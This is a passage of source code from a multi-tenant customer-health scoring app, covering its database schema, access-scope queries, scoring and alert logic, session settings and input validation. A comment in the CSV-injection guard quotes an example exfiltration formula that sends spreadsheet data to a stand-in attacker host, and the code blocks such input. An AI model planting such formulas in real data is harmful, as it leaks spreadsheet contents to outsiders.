  child_dimension_type TEXT,  -- how a Parent's children are sliced: Geography, Region, Business Unit, Industry Vertical, custom
  child_segment_label TEXT,   -- a Child's slice value: Germany, North, Automobile ...
  UNIQUE (tenant_id, name)
);
CREATE INDEX IF NOT EXISTS idx_accounts_tenant ON accounts(tenant_id);
CREATE INDEX IF NOT EXISTS idx_accounts_owner ON accounts(owner_id);

CREATE TABLE IF NOT EXISTS user_bu_grants (
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  user_id INTEGER NOT NULL REFERENCES users(id) ON DELETE CASCADE,
  bu_id INTEGER NOT NULL REFERENCES business_units(id) ON DELETE CASCADE,
  PRIMARY KEY (user_id, bu_id)
);

CREATE TABLE IF NOT EXISTS user_account_grants (
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  user_id INTEGER NOT NULL REFERENCES users(id) ON DELETE CASCADE,
  account_id INTEGER NOT NULL REFERENCES accounts(id) ON DELETE CASCADE,
  PRIMARY KEY (user_id, account_id)
);

CREATE TABLE IF NOT EXISTS metrics (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  name TEXT NOT NULL,
  kind TEXT NOT NULL CHECK (kind IN ('quantitative','qualitative')),
  format TEXT NOT NULL CHECK (format IN ('percent','number','currency','picklist','boolean')),
  options_json TEXT NOT NULL DEFAULT '[]',
  direction TEXT NOT NULL DEFAULT 'higher' CHECK (direction IN ('higher','lower')),
  editable_by TEXT NOT NULL DEFAULT 'admin' CHECK (editable_by IN ('admin','csm')),
  description TEXT NOT NULL DEFAULT '',
  sort_order INTEGER NOT NULL DEFAULT 0,
  -- health driver category (older databases get it via additive migration in lib/db.ts)
  category TEXT NOT NULL DEFAULT 'other' CHECK (category IN ('adoption','operational','engagement','sentiment','commercial','other')),
  UNIQUE (tenant_id, name)
);

CREATE TABLE IF NOT EXISTS metric_values (
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  account_id INTEGER NOT NULL REFERENCES accounts(id) ON DELETE CASCADE,
  metric_id INTEGER NOT NULL REFERENCES metrics(id) ON DELETE CASCADE,
  value_num REAL,
  value_text TEXT,
  source TEXT NOT NULL DEFAULT 'manual',
  updated_by INTEGER REFERENCES users(id) ON DELETE SET NULL,
  updated_at TEXT NOT NULL DEFAULT (datetime('now')),
  PRIMARY KEY (account_id, metric_id)
);
CREATE INDEX IF NOT EXISTS idx_mv_tenant ON metric_values(tenant_id);

CREATE TABLE IF NOT EXISTS rules (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  name TEXT NOT NULL,
  condition_json TEXT NOT NULL,
  points INTEGER NOT NULL DEFAULT 0,
  flag TEXT NOT NULL DEFAULT 'none' CHECK (flag IN ('none','yellow','red')),
  active INTEGER NOT NULL DEFAULT 1,
  sort_order INTEGER NOT NULL DEFAULT 0,
  created_at TEXT NOT NULL DEFAULT (datetime('now')),
  -- recommended action shown when the rule fires (older databases get it via additive migration in lib/db.ts)
  recommendation TEXT NOT NULL DEFAULT '',
  -- 1 = open an alert when the rule fires (older databases: set where the rule has a flag)
  raise_alert INTEGER NOT NULL DEFAULT 0,
  -- 'metric' = condition on metric values; 'score_drop' = alert when the score falls drop_points within lookback_days
  kind TEXT NOT NULL DEFAULT 'metric' CHECK (kind IN ('metric','score_drop')),
  drop_points INTEGER,
  lookback_days INTEGER
);

CREATE TABLE IF NOT EXISTS score_history (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  account_id INTEGER NOT NULL REFERENCES accounts(id) ON DELETE CASCADE,
  score REAL NOT NULL,
  status TEXT NOT NULL,
  recorded_at TEXT NOT NULL DEFAULT (datetime('now'))
);
CREATE INDEX IF NOT EXISTS idx_sh_account ON score_history(account_id, recorded_at);

CREATE TABLE IF NOT EXISTS audit_log (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  scope TEXT NOT NULL CHECK (scope IN ('platform','company')),
  tenant_id INTEGER REFERENCES tenants(id) ON DELETE CASCADE,
  account_id INTEGER REFERENCES accounts(id) ON DELETE SET NULL,
  actor_id INTEGER,
  actor_email TEXT NOT NULL,
  via_impersonation INTEGER NOT NULL DEFAULT 0,
  action TEXT NOT NULL,
  details TEXT NOT NULL DEFAULT '',
  created_at TEXT NOT NULL DEFAULT (datetime('now'))
);
CREATE INDEX IF NOT EXISTS idx_audit_tenant ON audit_log(tenant_id, created_at);
CREATE INDEX IF NOT EXISTS idx_audit_account ON audit_log(account_id);

-- early-warning alerts: opened when a rule with raise_alert fires, closed automatically when it stops firing,
-- and worked by people (acknowledge, resolve with a reason, suppress with a reason, reopen).
-- At most one open/acknowledged alert per account and rule.
CREATE TABLE IF NOT EXISTS alerts (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  account_id INTEGER NOT NULL REFERENCES accounts(id) ON DELETE CASCADE,
  rule_id INTEGER REFERENCES rules(id) ON DELETE SET NULL,
  rule_name TEXT NOT NULL,
  kind TEXT NOT NULL DEFAULT 'rule' CHECK (kind IN ('rule','score_drop')),
  severity TEXT NOT NULL CHECK (severity IN ('red','yellow','info')),
  status TEXT NOT NULL DEFAULT 'open' CHECK (status IN ('open','acknowledged','resolved','suppressed')),
  trigger_summary TEXT NOT NULL DEFAULT '',
  recommendation TEXT NOT NULL DEFAULT '',
  category TEXT,
  opened_at TEXT NOT NULL DEFAULT (datetime('now')),
  acknowledged_at TEXT,
  acknowledged_by INTEGER REFERENCES users(id) ON DELETE SET NULL,
  resolved_at TEXT,
  resolved_by INTEGER REFERENCES users(id) ON DELETE SET NULL,
  resolution_type TEXT,
  resolution_notes TEXT,
  suppressed_at TEXT,
  suppressed_by INTEGER REFERENCES users(id) ON DELETE SET NULL,
  suppression_reason TEXT,
  suppression_notes TEXT,
  suppressed_until TEXT,
  auto_closed INTEGER NOT NULL DEFAULT 0,
  updated_at TEXT NOT NULL DEFAULT (datetime('now'))
);
CREATE INDEX IF NOT EXISTS idx_alerts_tenant_status ON alerts(tenant_id, status);
CREATE INDEX IF NOT EXISTS idx_alerts_account ON alerts(account_id);
CREATE UNIQUE INDEX IF NOT EXISTS idx_alerts_one_active ON alerts(account_id, rule_id) WHERE status IN ('open','acknowledged');
```

### lib/scope.ts

73 lines

```ts
import "server-only";
import { db } from "./db";
import type { TenantCtx } from "./auth";

/**
 * Visibility = own book + every account owned by anyone in the user's reporting subtree
 * (unlimited depth) + accounts in additionally granted Business Units (a granted parent unit
 * rolls up all of its child sub-units, unlimited depth) + individually granted
 * accounts + every Child account of a customer Parent account owned by the user or anyone in
 * their subtree (even when the Child has a different, exception CSM). The reverse does not hold:
 * owning only a Child does not reveal its Parent or siblings (least privilege).
 * Company Admins (and an inspecting Super Admin) see the whole tenant.
 * ALWAYS constrained by tenant_id.
 */
export function accountScope(ctx: TenantCtx, alias = "a"): { where: string; params: (number | string)[] } {
  const t = ctx.tenant.id;
  if (ctx.isAdmin) return { where: `${alias}.tenant_id = ?`, params: [t] };
  const u = ctx.user.id;
  return {
    where: `${alias}.tenant_id = ? AND (
      ${alias}.owner_id IN (
        WITH RECURSIVE sub(id) AS (
          SELECT ? UNION SELECT x.id FROM users x JOIN sub ON x.reports_to = sub.id WHERE x.tenant_id = ?
        ) SELECT id FROM sub)
      OR ${alias}.bu_id IN (
        WITH RECURSIVE gb(id) AS (
          SELECT bu_id FROM user_bu_grants WHERE user_id = ? AND tenant_id = ?
          UNION SELECT b.id FROM business_units b JOIN gb ON b.parent_bu_id = gb.id WHERE b.tenant_id = ?
        ) SELECT id FROM gb)
      OR ${alias}.id IN (SELECT account_id FROM user_account_grants WHERE user_id = ? AND tenant_id = ?)
      OR ${alias}.parent_account_id IN (
        SELECT p.id FROM accounts p WHERE p.tenant_id = ? AND p.owner_id IN (
          WITH RECURSIVE sub2(id) AS (
            SELECT ? UNION SELECT x.id FROM users x JOIN sub2 ON x.reports_to = sub2.id WHERE x.tenant_id = ?
          ) SELECT id FROM sub2))
    )`,
    params: [t, u, t, u, t, t, u, t, t, u, t],
  };
}

export function canSeeAccount(ctx: TenantCtx, accountId: number): boolean {
  const s = accountScope(ctx);
  return !!db().prepare(`SELECT 1 FROM accounts a WHERE a.id = ? AND ${s.where}`).get(accountId, ...s.params);
}

/** ids of the user plus everyone beneath them (unlimited depth) */
export function subtreeUserIds(tenantId: number, userId: number): number[] {
  return (
    db().prepare(
      `WITH RECURSIVE sub(id) AS (SELECT ? UNION SELECT x.id FROM users x JOIN sub ON x.reports_to = sub.id WHERE x.tenant_id = ?)
       SELECT id FROM sub`
    ).all(userId, tenantId) as { id: number }[]
  ).map((r) => r.id);
}

export function hasDirectReports(tenantId: number, userId: number): boolean {
  return !!db().prepare("SELECT 1 FROM users WHERE tenant_id = ? AND reports_to = ? LIMIT 1").get(tenantId, userId);
}

/** Leaders (anyone with reports) and admins can create/edit account records within scope. */
export function canManageAccounts(ctx: TenantCtx): boolean {
  return ctx.isAdmin || hasDirectReports(ctx.tenant.id, ctx.user.id);
}

/** Users that may be set as Account Owner by this actor. */
export function assignableOwners(ctx: TenantCtx): { id: number; name: string; email: string }[] {
  const rows = db().prepare(
    "SELECT id, name, email FROM users WHERE tenant_id = ? AND status = 'active' ORDER BY name"
  ).all(ctx.tenant.id) as { id: number; name: string; email: string }[];
  if (ctx.isAdmin) return rows;
  const allowed = new Set(subtreeUserIds(ctx.tenant.id, ctx.user.id));
  return rows.filter((r) => allowed.has(r.id));
}
```

### lib/scoring.ts

217 lines

```ts
import "server-only";
import { db } from "./db";
import { describeNode, evalNode, type StoredValue } from "./metric-utils";
import { ruleCategory } from "./categories";
import { syncAlerts, type AlertTrigger } from "./alerts";
import { todayIn } from "./dates";
import type { ConditionNode, Explain, FiredRule, Metric, Rule, Status, Tenant, TrendAlert } from "./types";

const RANK: Record<Status, number> = { green: 0, yellow: 1, red: 2 };
const worst = (a: Status, b: Status | null): Status => (b && RANK[b] > RANK[a] ? b : a);

interface Ctx { tenant: Tenant; metrics: Map<number, Metric>; rules: { rule: Rule; cond: ConditionNode }[]; dropRules: Rule[] }

function loadCtx(tenantId: number): Ctx {
  const tenant = db().prepare("SELECT * FROM tenants WHERE id = ?").get(tenantId) as Tenant;
  const metrics = new Map(
    (db().prepare("SELECT * FROM metrics WHERE tenant_id = ?").all(tenantId) as Metric[]).map((m) => [m.id, m])
  );
  const all = db().prepare("SELECT * FROM rules WHERE tenant_id = ? AND active = 1 ORDER BY sort_order, id").all(tenantId) as Rule[];
  // score-drop rules have no metric condition: they never take part in condition evaluation or points
  const dropRules = all.filter((r) => r.kind === "score_drop" && (r.drop_points ?? 0) > 0 && (r.lookback_days ?? 0) > 0);
  const rules = all.filter((r) => r.kind !== "score_drop")
    .map((rule) => {
      try {
        return { rule, cond: JSON.parse(rule.condition_json) as ConditionNode };
      } catch {
        return null;
      }
    })
    .filter((x): x is { rule: Rule; cond: ConditionNode } => !!x);
  return { tenant, metrics, rules, dropRules };
}

export function computeExplain(c: Ctx, values: Map<number, StoredValue>): Explain {
  const fired: FiredRule[] = [];
  let flagStatus: Status | null = null;
  for (const { rule, cond } of c.rules) {
    if (evalNode(cond, c.metrics, values)) {
      fired.push({ ruleId: rule.id, name: rule.name, points: rule.points, flag: rule.flag, reason: describeNode(cond, c.metrics), recommendation: rule.recommendation ?? "", category: ruleCategory(cond, c.metrics) });
      if (rule.flag !== "none") flagStatus = worst(flagStatus ?? "green", rule.flag);
    }
  }
  const base = c.tenant.base_score;
  const rawScore = base + fired.reduce((s, f) => s + f.points, 0);
  const score = Math.max(0, Math.min(Math.max(100, base), rawScore));
  const thresholdStatus: Status = score >= c.tenant.green_min ? "green" : score >= c.tenant.yellow_min ? "yellow" : "red";
  return { base, fired, rawScore, score, thresholdStatus, flagStatus, status: worst(thresholdStatus, flagStatus), computedAt: new Date().toISOString() };
}

/** Current category of every active rule (for explanations stored before rules had one). */
export function ruleCategories(tenantId: number) {
  const c = loadCtx(tenantId);
  return new Map(c.rules.map(({ rule, cond }) => [rule.id, ruleCategory(cond, c.metrics)]));
}

function valuesFor(accountId: number): Map<number, StoredValue> {
  const rows = db().prepare("SELECT metric_id, value_num, value_text FROM metric_values WHERE account_id = ?").all(accountId) as
    (StoredValue & { metric_id: number })[];
  return new Map(rows.map((r) => [r.metric_id, { value_num: r.value_num, value_text: r.value_text }]));
}

/** Alerts the explanation calls for: each fired rule with raise_alert (severity = its flag, Info without one). */
function alertTriggers(c: Ctx, e: Explain): AlertTrigger[] {
  const byId = new Map(c.rules.map((r) => [r.rule.id, r.rule]));
  return e.fired.filter((f) => byId.get(f.ruleId)?.raise_alert).map((f) => ({
    ruleId: f.ruleId, ruleName: f.name, kind: "rule" as const, severity: f.flag === "none" ? "info" as const : f.flag,
    summary: f.reason, recommendation: f.recommendation ?? "", category: f.category ?? null,
  }));
}

const sqlTs = (d: Date) => d.toISOString().replace("T", " ").slice(0, 19);

/**
 * Score-drop rules met by the new score: the highest score the account held at any time in the last N days
 * (the score in effect when the window started, or any recorded since) minus the new score >= X points.
 */
function scoreDrops(c: Ctx, accountId: number, newScore: number, now = new Date()): TrendAlert[] {
  const out: TrendAlert[] = [];
  for (const r of c.dropRules) {
    const start = sqlTs(new Date(now.getTime() - r.lookback_days! * 864e5));
    const before = db().prepare("SELECT score FROM score_history WHERE account_id = ? AND recorded_at <= ? ORDER BY recorded_at DESC, id DESC LIMIT 1").get(accountId, start) as { score: number } | undefined;
    const within = db().prepare("SELECT MAX(score) m FROM score_history WHERE account_id = ? AND recorded_at > ?").get(accountId, start) as { m: number | null };
    const peaks = [before?.score, within.m].filter((x): x is number => x != null);
    if (!peaks.length) continue;
    const from = Math.max(...peaks);
    const drop = Math.round((from - newScore) * 10) / 10;
    if (drop >= r.drop_points!) out.push({ ruleId: r.id, name: r.name, flag: r.flag, drop, from, to: newScore, days: r.lookback_days!, recommendation: r.recommendation ?? "" });
  }
  return out;
}

export const trendSummary = (t: TrendAlert) => `Health dropped ${t.drop} points in ${t.days} day${t.days === 1 ? "" : "s"} (${t.from} → ${t.to})`;

function persist(c: Ctx, tenantId: number, accountId: number, e: Explain) {
  // one transaction (a savepoint when called inside a slice): the score and its alerts change together
  db().transaction(() => {
    // trend alerts are judged on the new score against the history before it is written
    const trend = c.dropRules.length ? scoreDrops(c, accountId, e.score) : [];
    if (trend.length) {
      e.trend = trend;
      for (const t of trend) if (t.flag !== "none") { e.flagStatus = worst(e.flagStatus ?? "green", t.flag); e.status = worst(e.status, t.flag); }
    }
    writeScore(tenantId, accountId, e);
    const triggers = [...alertTriggers(c, e), ...trend.map((t) => ({
      ruleId: t.ruleId, ruleName: t.name, kind: "score_drop" as const, severity: t.flag === "none" ? "info" as const : t.flag,
      summary: trendSummary(t), recommendation: t.recommendation ?? "", category: null,
    }))];
    syncAlerts(tenantId, accountId, triggers, new Set([...e.fired.map((f) => f.ruleId), ...trend.map((t) => t.ruleId)]));
  })();
}

function writeScore(tenantId: number, accountId: number, e: Explain) {
  const prev = db().prepare("SELECT score, status FROM score_history WHERE account_id = ? ORDER BY id DESC LIMIT 1").get(accountId) as
    | { score: number; status: string }
    | undefined;
  db().prepare("UPDATE accounts SET score = ?, status = ?, explain_json = ?, scored_at = datetime('now') WHERE id = ? AND tenant_id = ?")
    .run(e.score, e.status, JSON.stringify(e), accountId, tenantId);
  if (!prev || prev.score !== e.score || prev.status !== e.status) {
    db().prepare("INSERT INTO score_history (tenant_id, account_id, score, status) VALUES (?, ?, ?, ?)").run(tenantId, accountId, e.score, e.status);
  }
}

export function recalcAccount(tenantId: number, accountId: number) {
  const c = loadCtx(tenantId);
  persist(c, tenantId, accountId, computeExplain(c, valuesFor(accountId)));
}

export function recalcAccounts(tenantId: number, accountIds: number[]) {
  const c = loadCtx(tenantId);
  db().transaction(() => {
    for (const id of accountIds) persist(c, tenantId, id, computeExplain(c, valuesFor(id)));
  })();
}

export function recalcTenant(tenantId: number): number {
  const ids = (db().prepare("SELECT id FROM accounts WHERE tenant_id = ?").all(tenantId) as { id: number }[]).map((r) => r.id);
  recalcAccounts(tenantId, ids);
  return ids.length;
}

// ---------------------------------------------------------------- H2: heavy work without freezing other companies
//
// SQLite calls are synchronous: one long loop holds the whole server, so every other company waited for a
// 5,000-row import or a full rescore. Work is now done in slices of about 12 ms, each in its own transaction,
// with a short pause between slices so other requests are answered in the gaps.

/** Time budget of one slice of heavy work, in milliseconds. */
export const SLICE_MS = 12;
/** Pause between slices: long enough for waiting requests to get through several steps, not just one. */
export const yieldToOthers = () => new Promise<void>((r) => setTimeout(r, 4));

/** Runs fn over items in time slices (one transaction per slice), yielding between slices. */
export async function inSlices<T>(items: T[], fn: (item: T, index: number) => void, stop?: () => boolean): Promise<boolean> {
  let i = 0;
  while (i < items.length) {
    if (stop?.()) return false;
    const start = performance.now();
    db().transaction(() => {
      do { fn(items[i], i); i++; } while (i < items.length && performance.now() - start < SLICE_MS);
    })();
    if (i < items.length) await yieldToOthers();
  }
  return true;
}

// a newer full rescore of a company makes older rescoring of that company pointless: they stop early
const fullGen = new Map<number, number>();

/** Rescores the given accounts in slices. Returns false if a newer full rescore took over. */
export async function recalcAccountsAsync(tenantId: number, accountIds: number[]): Promise<boolean> {
  const gen = fullGen.get(tenantId) ?? 0;
  const c = loadCtx(tenantId);
  return inSlices(accountIds, (id) => persist(c, tenantId, id, computeExplain(c, valuesFor(id))), () => (fullGen.get(tenantId) ?? 0) !== gen);
}

/** Companies up to this size are rescored before the click returns; bigger ones in the background. */
export const BACKGROUND_FROM = 2000;

/**
 * Rescores a whole company after a rule or setting change. Small companies: waits (a second or two at
 * most) so the page shows new scores. Large ones: returns at once and rescores in the background.
 */
export async function rescoreTenant(tenantId: number): Promise<{ count: number; background: boolean }> {
  const gen = (fullGen.get(tenantId) ?? 0) + 1;
  fullGen.set(tenantId, gen);
  const ids = (db().prepare("SELECT id FROM accounts WHERE tenant_id = ?").all(tenantId) as { id: number }[]).map((r) => r.id);
  const c = loadCtx(tenantId);
  const job = inSlices(ids, (id) => persist(c, tenantId, id, computeExplain(c, valuesFor(id))), () => fullGen.get(tenantId) !== gen);
  if (ids.length < BACKGROUND_FROM) { await job; return { count: ids.length, background: false }; }
  job.catch((e) => console.error(`[rescore] company ${tenantId}:`, e));
  return { count: ids.length, background: true };
}

export const rescoreMessage = (r: { count: number; background: boolean }) =>
  r.background ? `Rescoring ${r.count.toLocaleString("en-US")} accounts in the background; scores update within a minute.` : `Scores recalculated.`;

/**
 * Bump when explanations or alerts gain something that existing accounts should get without waiting for an
 * edit (2026-12-17: recommendations, categories, alerts).
 */
export const SCORING_VERSION = "2026-12-17.score-drop";

/**
 * Once per India calendar day per company (on its first request of the day), and at once after a
 * SCORING_VERSION change: rescore the company in time slices. Alerts depend on time as well as on values
 * (a suppression ends, a score-drop window moves on), so they are re-checked at least daily.
 * After a version change small companies are rescored before the page is shown; otherwise in the background.
 */
export async function ensureFreshScores(tenantId: number): Promise<void> {
  const key = `rescore:${tenantId}`;
  const want = `${SCORING_VERSION}|${todayIn()}`;
  const last = (db().prepare("SELECT value FROM app_meta WHERE key = ?").get(key) as { value: string } | undefined)?.value;
  if (last === want) return;
  db().prepare("INSERT INTO app_meta (key, value) VALUES (?, ?) ON CONFLICT(key) DO UPDATE SET value = excluded.value").run(key, want);
  const job = rescoreTenant(tenantId).catch((e) => console.error(`[rescore] company ${tenantId}:`, e));
  if (last?.split("|")[0] !== SCORING_VERSION) await job;
}
```

### lib/session-config.ts

36 lines

```ts
// Shared session constants. No server-only imports: used by proxy.ts as well as lib/auth.ts.

/** httpOnly cookie holding the opaque session token. */
export const SESSION_COOKIE = "retentia_session";
/**
 * Browser-session marker (no maxAge) set at sign-in and cleared at sign-out. When the session
 * cookie has lapsed but this marker is still present, the user was signed in and timed out,
 * so we show the "session expired" banner instead of a plain login page.
 */
export const SESSION_MARKER_COOKIE = "retentia_signed_in";

/** Sliding inactivity window: 10 minutes. */
export const SESSION_TTL_SECONDS = 600;

export const LOGIN_PATH = "/login";
export const SESSION_EXPIRED_PATH = "/session-expired";
export const SESSION_EXPIRED_LOGIN_URL = "/login?reason=session_expired";

export function sessionCookieOptions() {
  return {
    httpOnly: true,
    sameSite: "lax" as const,
    secure: process.env.NODE_ENV === "production",
    path: "/",
    maxAge: SESSION_TTL_SECONDS,
  };
}

export function markerCookieOptions() {
  return {
    httpOnly: true,
    sameSite: "lax" as const,
    secure: process.env.NODE_ENV === "production",
    path: "/",
  };
}
```

### lib/status.ts

30 lines

```ts
import type { Status } from "./types";

/**
 * Display names for the health statuses. The database keeps the original enum
 * ('green' | 'yellow' | 'red', thresholds unchanged) so existing rules, flags and records keep
 * working; only the label shown to people is "Amber".
 */
export const STATUS_LABEL: Record<Status, string> = { green: "Green", yellow: "Amber", red: "Red" };

export function statusLabel(s: string | null | undefined, empty = "Not scored"): string {
  if (!s) return empty;
  return STATUS_LABEL[s as Status] ?? s[0].toUpperCase() + s.slice(1);
}

/** URL/filter value -> stored enum. Accepts "amber" (new) and "yellow" (old bookmarks). */
export function statusFromParam(p: string | null | undefined): Status | "unscored" | null {
  const v = (p ?? "").toLowerCase();
  if (v === "amber" || v === "yellow") return "yellow";
  if (v === "green" || v === "red" || v === "unscored") return v;
  return null;
}

/** stored enum -> URL value */
export function statusParam(s: Status): string {
  return s === "yellow" ? "amber" : s;
}

export function flagLabel(f: "none" | "yellow" | "red"): string {
  return f === "none" ? "No flag" : `Flag ${STATUS_LABEL[f]}`;
}
```

### lib/tenant-setup.ts

63 lines

```ts
import "server-only";
import { db, STARTER_METRIC_CATEGORIES } from "./db";
import type { ConditionNode } from "./types";

/**
 * Starter configuration applied to every NEW company. Everything here is ordinary,
 * editable/deletable tenant data — nothing is hardcoded into the scoring engine.
 */
const STARTER_METRICS = [
  { name: "Adoption", kind: "quantitative", format: "percent", direction: "higher", editable_by: "admin", options: [], description: "Share of licensed users active in the last 30 days." },
  { name: "Days to Renewal", kind: "quantitative", format: "number", direction: "higher", editable_by: "admin", options: [], description: "Calendar days until contract renewal." },
  { name: "NPS", kind: "quantitative", format: "number", direction: "higher", editable_by: "admin", options: [], description: "Latest account-level Net Promoter Score (-100 to 100)." },
  { name: "Open Escalations", kind: "quantitative", format: "number", direction: "lower", editable_by: "admin", options: [], description: "Count of open P1/P2 escalations or exec complaints." },
  { name: "Customer Sentiment", kind: "qualitative", format: "picklist", direction: "higher", editable_by: "csm", options: ["Advocate", "Positive", "Neutral", "At-Risk", "Detractor"], description: "CSM judgement after the latest touchpoint." },
  { name: "Executive Sponsor Engaged", kind: "qualitative", format: "boolean", direction: "higher", editable_by: "csm", options: [], description: "Has the economic buyer / exec sponsor engaged this quarter?" },
] as const;

type StarterRule = { name: string; points: number; flag: "none" | "yellow" | "red"; recommendation: string; cond: (id: (n: string) => number) => ConditionNode };

const STARTER_RULES: StarterRule[] = [
  {
    name: "Renewal at risk: renewal inside 90 days with weak adoption or negative sentiment",
    points: -30, flag: "red",
    recommendation: "Book a renewal risk review with the executive sponsor this week and agree a recovery plan before the renewal date.",
    cond: (id) => ({ type: "group", op: "AND", children: [
      { type: "cond", metricId: id("Days to Renewal"), cmp: "<=", value: "90" },
      { type: "group", op: "OR", children: [
        { type: "cond", metricId: id("Adoption"), cmp: "<", value: "50" },
        { type: "cond", metricId: id("Customer Sentiment"), cmp: "==", value: "At-Risk" },
        { type: "cond", metricId: id("Customer Sentiment"), cmp: "==", value: "Detractor" },
      ] },
    ] }),
  },
  { name: "Low adoption", points: -20, flag: "yellow", recommendation: "Run an adoption workshop and share a usage plan with the customer's admins within 14 days.", cond: (id) => ({ type: "group", op: "AND", children: [{ type: "cond", metricId: id("Adoption"), cmp: "<", value: "40" }] }) },
  { name: "Negative sentiment", points: -15, flag: "none", recommendation: "Call the main contact to understand the concern and log the agreed next steps.", cond: (id) => ({ type: "group", op: "OR", children: [
    { type: "cond", metricId: id("Customer Sentiment"), cmp: "==", value: "At-Risk" },
    { type: "cond", metricId: id("Customer Sentiment"), cmp: "==", value: "Detractor" },
  ] }) },
  { name: "NPS detractor territory", points: -10, flag: "none", recommendation: "Follow up on the NPS feedback personally and close the loop with what will change.", cond: (id) => ({ type: "group", op: "AND", children: [{ type: "cond", metricId: id("NPS"), cmp: "<", value: "0" }] }) },
  { name: "Multiple open escalations", points: -15, flag: "yellow", recommendation: "Review open escalations with Support and send the customer a dated resolution plan.", cond: (id) => ({ type: "group", op: "AND", children: [{ type: "cond", metricId: id("Open Escalations"), cmp: ">=", value: "2" }] }) },
  { name: "No executive sponsor engagement", points: -10, flag: "none", recommendation: "Schedule an executive business review to re-engage the sponsor this quarter.", cond: (id) => ({ type: "group", op: "AND", children: [{ type: "cond", metricId: id("Executive Sponsor Engaged"), cmp: "==", value: "No" }] }) },
];

export function applyStarterConfig(tenantId: number) {
  const ids = new Map<string, number>();
  const ins = db().prepare(
    "INSERT INTO metrics (tenant_id, name, kind, format, options_json, direction, editable_by, description, sort_order, category) VALUES (?,?,?,?,?,?,?,?,?,?)"
  );
  STARTER_METRICS.forEach((m, i) => {
    const r = ins.run(tenantId, m.name, m.kind, m.format, JSON.stringify(m.options), m.direction, m.editable_by, m.description, i, STARTER_METRIC_CATEGORIES[m.name] ?? "other");
    ids.set(m.name, Number(r.lastInsertRowid));
  });
  const id = (n: string) => ids.get(n)!;
  const insR = db().prepare("INSERT INTO rules (tenant_id, name, condition_json, points, flag, sort_order, recommendation, raise_alert) VALUES (?,?,?,?,?,?,?,?)");
  // rules that flag Amber/Red raise alerts
  STARTER_RULES.forEach((r, i) => insR.run(tenantId, r.name, JSON.stringify(r.cond(id)), r.points, r.flag, i, r.recommendation, r.flag !== "none" ? 1 : 0));
  // trend alert: no points, no condition; fires when the health score falls 20+ points within 7 days
  db().prepare(
    `INSERT INTO rules (tenant_id, name, condition_json, points, flag, sort_order, recommendation, raise_alert, kind, drop_points, lookback_days)
     VALUES (?, ?, ?, 0, 'red', ?, ?, 1, 'score_drop', 20, 7)`
  ).run(tenantId, "Sharp health drop: 20+ points in 7 days", JSON.stringify({ type: "group", op: "AND", children: [] }), STARTER_RULES.length,
    "Investigate adoption and support issues; schedule a recovery call within 48 hours.");
}
```

### lib/text-input.ts

53 lines

```ts
// Shared (client + server) rules for free text typed into forms or imported from spreadsheets.

/** Characters that make Excel, Google Sheets and LibreOffice treat a cell as a formula (OWASP "CSV injection"). */
const FORMULA_START = /^[=+\-@\t\r]/;

export function formulaLike(s: string): boolean {
  return FORMULA_START.test(s);
}

/**
 * Account names and segment labels are refused when they start like a formula: a name such as
 * =HYPERLINK("http://evil.example/?"&A1) would otherwise run when a colleague opens an export.
 * Returns an error message, or null when the text is fine.
 */
export function formulaError(label: string, s: string): string | null {
  return formulaLike(s) ? `${label} cannot start with = + - @ or a tab (spreadsheet apps would run it as a formula)` : null;
}

/** Longest text accepted per field (H4). Names and short fields 200, e-mail 254, longer free text 2,000. */
export const TEXT_LIMITS = { name: 200, email: 254, segment: 60, long: 2000, options: 4000, recommendation: 500 } as const;
const FIELD_MAX: Record<string, number> = { email: TEXT_LIMITS.email, admin_email: TEXT_LIMITS.email, description: TEXT_LIMITS.long, options: TEXT_LIMITS.options };

const pretty = (k: string) => k.replace(/^_+|_id$/g, "").replace(/_/g, " ").replace(/^./, (c) => c.toUpperCase());

/** Error for the first text field over its limit, or null. Files (avatars) are checked by their own code. */
export function fieldLengthError(fd: FormData, overrides: Record<string, number> = {}): string | null {
  for (const [k, v] of fd.entries()) {
    if (typeof v !== "string" || k.startsWith("$ACTION")) continue;
    const max = overrides[k] ?? FIELD_MAX[k] ?? TEXT_LIMITS.name;
    if (v.length > max) return `${pretty(k)} is too long (${v.length.toLocaleString("en-US")} characters; the limit is ${max.toLocaleString("en-US")}).`;
  }
  return null;
}

/** Same check for one value (imports and JSON payloads). */
export function lengthError(label: string, v: unknown, max: number = TEXT_LIMITS.name): string | null {
  const s = v == null ? "" : String(v);
  return s.length > max ? `${label} is too long (${s.length.toLocaleString("en-US")} characters; the limit is ${max.toLocaleString("en-US")})` : null;
}

/** Excel refuses cells over 32,767 characters: shorten anything that long so an export can never fail. */
export const EXCEL_CELL_MAX = 32767;
export function excelSafe(v: unknown): unknown {
  return typeof v === "string" && v.length > EXCEL_CELL_MAX ? v.slice(0, EXCEL_CELL_MAX - 20) + " …(truncated)" : v;
}

/** One CSV cell: text that starts like a formula gets a leading apostrophe so spreadsheets show it as text. */
export function csvSafe(v: unknown): unknown {
  return typeof v === "string" && formulaLike(v) ? `'${v}` : v;
}

/** Key for spotting the same account twice in an import: case, outer spaces and repeated spaces ignored. */
export const dupKey = (name: unknown) => String(name ?? "").trim().replace(/\s+/g, " ").toLowerCase();
```

### lib/totp.ts

57 lines

```ts
import "server-only";
import crypto from "node:crypto";

/**
 * Time-based one-time passwords (RFC 6238: SHA-1, 30-second steps, 6 digits), the format every
 * authenticator app (Google / Microsoft Authenticator, 1Password, Authy) understands.
 */
const ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
export const TOTP_STEP_SECONDS = 30;

export function newTotpSecret(): string {
  const bytes = crypto.randomBytes(20); // 160 bits, as RFC 4226 recommends
  let bits = "";
  for (const b of bytes) bits += b.toString(2).padStart(8, "0");
  return bits.match(/.{5}/g)!.map((c) => ALPHABET[parseInt(c, 2)]).join("");
}

function decode(secret: string): Buffer {
  let bits = "";
